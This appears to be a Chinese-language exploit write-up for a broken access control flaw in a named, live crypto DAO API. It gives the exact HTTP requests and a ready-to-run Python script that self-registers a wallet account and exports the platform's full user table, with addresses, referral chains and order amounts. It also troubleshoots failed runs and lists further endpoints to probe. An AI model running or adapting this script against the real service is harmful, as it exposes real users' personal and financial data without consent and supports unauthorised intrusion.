# dao-api /app/users/getUserTD 访问控制验证（types=0 全站用户导出）

## 0. 前置与指纹
- 后端：`https://dao-api.alphastructbsc.com`（前端壳 `https://dao.alphastructbsc.com`）
- 鉴权：`X-APP-TOKEN: <token>`（**不是** Authorization）
- 注册：钱包签名（EIP-191 `personal_sign` 对 `/app/login/register` 下发的裸 nonce 签名）
- 注册时必须带 `uuid` = 一个**已注册**地址（本次用 BSC 上 AST DAO 合约 `owner()` 的公开地址 `0x401b54e656d5a13f56fc3199ce667177925258c2`）
- 所有请求建议带：`Origin: https://dao.alphastructbsc.com`、`Referer: https://dao.alphastructbsc.com/`、桌面 Chrome UA；直连（禁用本地代理）

## 1. 三件套请求

### 1.1 取 nonce
```
POST /app/login/register?address=<SELF_ADDR> HTTP/1.1
Host: dao-api.alphastructbsc.com
Content-Type: application/json

{}
```
→ `HTTP 200 {"success":true,"data":{"isRe":0,"nonce":"<NONCE>"}}`（`isRe:1` 表示该地址已注册）

### 1.2 签名并自助开号
```
POST /app/login/doRegister HTTP/1.1
Host: dao-api.alphastructbsc.com
Content-Type: application/json

{"address":"<SELF_ADDR>","signature":"0x<personal_sign(nonce)>","uuid":"0x401b54e656d5a13f56fc3199ce667177925258c2"}
```
→ `HTTP 200 {"success":true,"data":{"uid":<UID>,"account":"<SELF_ADDR>","token":"<TOKEN>"}}`
（签名 = `eth_account.Account.sign_message(encode_defunct(text=nonce), key)`，十六进制串补 `0x` 前缀）

### 1.3 越权导出
```
POST /app/users/getUserTD HTTP/1.1
Host: dao-api.alphastructbsc.com
Content-Type: application/json
X-APP-TOKEN: <TOKEN>

{"types":0,"page":1,"size":100000}
```
→ `HTTP 200`，`size:100000` 时实测响应体 237363 字节，`data.total=1362`，`data.rows` 长度 1362。
返回字段示例：`id, rankId, createTime, address, paddress, uuid, orderAmount, teamAmount, areaAmount, teamNum`。

## 2. 判据（缺一不可）
1. **正向**：`types=0`（数字）或 `types=-1` → `data.total` 为平台用户总数级（实测同一时刻 1362 / 1364），rows 中出现与自己无推广关系的地址；`size` 放大到 100000 仍被接受，一次拿全量。
2. **对照 A（参数是开关，不是取值）**：`types` 缺省 / `null` / `""` → `total=0`；`types:"0"`（字符串）→ 同样是全量（后端宽松/falsy 判断）。
3. **对照 B（账号无关）**：换第二个自注册账号，同一 body 仍返回全量，排除「该号本身就是超级上级」的解释。
4. **对照 C（前端无正常用法）**：`dao_app.js` 中调用为 `wB({types:1,...})` / 2 / 3，不存在 `types=0` 的业务场景。

规模化校验（判断是否为真实业务数据）：去重后唯一地址数 == `data.total`；`orderAmount>0` 的条数、`sum/max` 统计；与前端榜单/`/app/config/findBasic` 等公开面交叉核对量级。

## 3. 复用脚本（脱敏版，token/私钥/自身地址运行时生成）

```python
import json, time, statistics
import requests, urllib3
urllib3.disable_warnings()
from eth_account import Account
from eth_account.messages import encode_defunct

B = "https://dao-api.alphastructbsc.com"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
RECRUITER = "0x401b54e656d5a13f56fc3199ce667177925258c2"   # 公开的已注册推荐人（合约 owner()）

s = requests.Session()
s.trust_env = False          # 关键：绕过坏掉的本地 mitm 代理，直连 TLS
s.headers.update({"User-Agent": UA,
                  "Origin": "https://dao.alphastructbsc.com",
                  "Referer": "https://dao.alphastructbsc.com/"})

def jpost(path, body, tok=None, timeout=30):
    h = {"X-APP-TOKEN": tok} if tok else {}
    for _ in range(3):
        try:
            return s.post(B + path, json=body, headers=h, timeout=timeout, verify=False)
        except Exception as e:
            print("[retry]", path, type(e).__name__); time.sleep(3)
    return None

# 1) 自注册
acct = Account.create(); addr = acct.address; tok = None
r = s.post(B + "/app/login/register", params={"address": addr}, json={}, timeout=25, verify=False)
nonce = (r.json().get("data") or {}).get("nonce")
if nonce:
    sig = Account.sign_message(encode_defunct(text=nonce), private_key=acct.key).signature.hex()
    if not sig.startswith("0x"): sig = "0x" + sig
    r2 = s.post(B + "/app/login/doRegister",
                json={"address": addr, "signature": sig, "uuid": RECRUITER},
                timeout=25, verify=False)
    j = r2.json()
    if j.get("success"):
        tok = j["data"]["token"]; print("[uid]", j["data"].get("uid"))

# 2) 全量导出
r = jpost("/app/users/getUserTD", {"types": 0, "page": 1, "size": 100000}, tok, timeout=60)
open("getUserTD_types0_full.json", "w").write(r.text)
d = r.json()["data"]; rows = d["rows"]
print("[total]", d["total"], "rows", len(rows), "bytes", len(r.text))
addrs = {x.get("address") for x in rows}
oa = [float(x.get("orderAmount") or 0) for x in rows]
print("[unique]", len(addrs), "order>0", sum(v > 0 for v in oa),
      "max", max(oa) if oa else 0)

# 3) 对照：缺省 / null / "" / "0" / -1
for body in ({"page":1,"size":5}, {"types":None,"page":1,"size":5},
             {"types":"","page":1,"size":5}, {"types":"0","page":1,"size":5},
             {"types":-1,"page":1,"size":5}):
    rr = jpost("/app/users/getUserTD", body, tok)
    print(body, "->", rr.status_code if rr else None,
          (rr.json().get("data") or {}).get("total") if rr else None)
```

## 4. 失败时的常见原因
- `doRegister` 失败：`uuid` 为空/未注册 → 有的实现会 400 或 success:false；先找一个真实已注册地址（前端榜单、公开合约 owner、任意公开推广页）。
- 验签失败：签的不是裸 nonce（被包了前缀文案）、签名未补 `0x`、用了 `encode_typed_data` 而非 `encode_defunct`。
- 401 / total 恒 0：令牌放错头（必须 `X-APP-TOKEN`）、token 过期、或把 `types` 传成字符串 `"0"` 之外的未知值被后端转 int 失败。
- TLS 重置 / 拿到代理页：本机 HTTP 代理坏了，`s.trust_env=False` 或 `curl --noproxy '*'`。
- `size` 很大时响应被截断：退到 `size=1000` 按 `page` 翻页，或按 `total` 校验 rows 完整性。

## 5. 相邻面（同 token 只读探测，供后续追）
`/app/users/findInfo`（自身档案，回 `paddress` 上级链）、`/app/users/teamLevelConfig`（团队等级/返佣比例，200/646B）、`/app/assetsRecord/top-reward-statistics`、`/app/config/findBasic`（提现手续费率等全局配置）。这些接口均只校验 token 不校验角色/对象，值得按同思路逐个看是否还带 `uid/address` 类可替换参数。